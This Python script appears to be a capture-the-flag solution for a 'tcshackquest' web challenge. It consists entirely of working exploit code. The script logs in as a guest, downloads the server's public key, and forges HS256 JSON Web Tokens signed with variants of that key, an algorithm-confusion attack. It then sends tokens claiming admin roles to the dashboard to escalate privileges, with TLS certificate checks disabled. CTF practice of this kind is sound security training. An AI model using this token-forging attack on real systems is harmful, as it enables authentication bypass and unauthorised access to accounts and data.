import hmac, hashlib, base64, json, urllib.request, urllib.parse, ssl, re, http.cookiejar

def b64url(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(cj),
    urllib.request.HTTPSHandler(context=ctx)
)

# 1. Login as guest
data = urllib.parse.urlencode({"role": "guest", "password": "test"}).encode()
req = urllib.request.Request("http://challenge.tcshackquest.com:22299/login", data=data, method="POST")
r = opener.open(req)
print("[+] Logged in as guest, status:", r.status)

# 2. Get exact public key bytes
r = opener.open("http://challenge.tcshackquest.com:22299/key")
exact = r.read()
print("[+] Exact key length:", len(exact))
print(exact[:80])
open("exact_key.bin", "wb").write(exact)

# 3. Prepare variants
variants = {
    "exact": exact,
    "exact_rstrip": exact.rstrip(),
    "exact_lf": exact.replace(b"\r\n", b"\n"),
    "exact_crlf": exact.replace(b"\n", b"\r\n"),
    "exact_no_final": exact.rstrip(b"\n\r"),
    "body_only": re.sub(rb'-----.*?-----|\s+', b'', exact),
}

header = {"alg": "HS256", "typ": "JWT"}
h = b64url(json.dumps(header, separators=(',',':')))

payloads = [
    {"name": "admin", "id": 1, "role": "admin", "exp": 1999999999},
    {"name": "admin", "id": 1, "role": "questnight", "exp": 1999999999},
    {"name": "nobody", "id": 1, "role": "nobody", "exp": 1999999999},
]

print("\n[+] Testing forged tokens...")
for pi, payload in enumerate(payloads):
    p = b64url(json.dumps(payload, separators=(',',':')))
    si = f"{h}.{p}".encode()
    for vname, key in variants.items():
        sig = hmac.new(key, si, hashlib.sha256).digest()
        token = f"{h}.{p}.{b64url(sig)}"
        req = urllib.request.Request(
            "http://challenge.tcshackquest.com:22299/dashboard",
            headers={"Cookie": f"token={token}"}
        )
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=6) as resp:
                body = resp.read().decode(errors="replace")
                if any(x in body for x in ["Welcome, admin", "Welcome, questnight", "Welcome, nobody", "HQ11{"]):
                    print("\n*** SUCCESS ***")
                    print("Payload:", payload)
                    print("Variant:", vname)
                    print("Token:", token)
                    open("SUCCESS.html", "w", encoding="utf-8").write(body)
                    print(body[:1000])
                    exit(0)
                else:
                    print(f"[{pi}/{vname}] 200 but not elevated")
        except urllib.error.HTTPError as e:
            print(f"[{pi}/{vname}] {e.code}")

print("\n[-] No success with these variants")